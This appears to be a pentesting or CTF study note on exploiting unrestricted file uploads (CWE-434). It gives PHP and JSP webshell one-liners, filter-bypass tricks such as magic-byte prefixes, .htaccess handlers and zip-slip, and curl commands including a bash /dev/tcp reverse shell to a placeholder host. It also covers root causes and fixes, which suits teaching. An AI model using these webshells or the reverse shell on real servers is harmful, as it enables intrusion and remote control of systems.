# File upload → webshell (CWE-434)

**Signs**: avatar/attachment/document/plugin/theme upload; uploaded files served back from a URL
(`/uploads/x.png`); PHP/ASP/JSP stack (they execute files by extension).

## 1. Learn the rules
Upload a normal image, find its URL (response, HTML, `/uploads/`). Then test what's checked:
extension, `Content-Type`, magic bytes, image parsing, filename sanitising.

## 2. Webshells
```php
<?php system($_GET['c']); ?>                     (shell.php → /uploads/shell.php?c=id)
<?php echo file_get_contents('/flag/flag'); ?>
GIF89a;<?php system($_GET['c']); ?>              (passes magic-byte check)
```
JSP: `<% Runtime.getRuntime().exec(request.getParameter("c")); %>`; ASPX via `cmd.exe /c`.
Ready-made: `scripts/web/shells/` (`shell.php`, `shell.phtml`, `revshell.php`).

## 3. Bypasses
| Check | Bypass |
|---|---|
| Extension denylist | `.phtml .php5 .php7 .phar .pht .phps .PhP .php.` , `shell.php%00.png` (old) |
| Extension allowlist (last ext) | `shell.png.php` / `shell.php.png` + Apache `AddHandler` quirk |
| `Content-Type` | set `image/png` in the multipart part (Burp) |
| Magic bytes | prepend `GIF89a;` or a real PNG header; polyglot images (exiftool comment) |
| Can't upload .php | upload `.htaccess`: `AddType application/x-httpd-php .png` then `x.png` |
| Executes nowhere | combine with LFI ([lfi-path-traversal](lfi-path-traversal.md)) or path traversal in filename (`../../var/www/html/s.php`) |
| Image re-encoded | put payload in a chunk that survives (IDAT tricks) or use LFI on non-image upload |
| ZIP extraction | zip-slip `../../` entries; symlinks in archives |

## 4. Use it
```bash
curl -s "$T/uploads/shell.php?c=cat+/flag/flag"
curl -s "$T/uploads/shell.php" --data-urlencode "c=bash -c 'bash -i >& /dev/tcp/YOU/443 0>&1'"
```
→ [reverse-shells](../11-post-exploitation/reverse-shells.md), [find-the-flag](../11-post-exploitation/find-the-flag.md)

CMS admin = upload by design: WordPress plugin/theme upload or theme editor →
[wordpress](../08-vuln-apps/wordpress.md#3-admin--code-execution).

Seen in: DVWA/bWAPP "Unrestricted File Upload", `wordpress` (plugin zip upload after admin).

## Why it happens
Uploaded files are stored **inside the web root** with a name/extension the user controls, and the
server executes some extensions (`.php`, `.phtml`, `.jsp`). Checks are done on things the client
controls (`Content-Type`, the extension denylist, "magic bytes" only).
```php
move_uploaded_file($_FILES['f']['tmp_name'], "uploads/" . $_FILES['f']['name']);   // shell.php → runs
if ($_FILES['f']['type'] != "image/png") die();                                      // client-set header
```

## Fix
- Store outside the web root (or in object storage), generate a random name, serve via a handler
  with `Content-Disposition: attachment` and a fixed safe `Content-Type`.
- Allowlist extensions **and** verify content (re-encode images); disable script execution in the
  upload folder; size limits.

**Explain it (exam)**: "Unrestricted upload of file with dangerous type (CWE-434): the upload keeps the
`.php` extension inside the web root, so requesting the file executes our web shell. Fix: random names
outside the web root, extension allowlist, no execution in uploads."
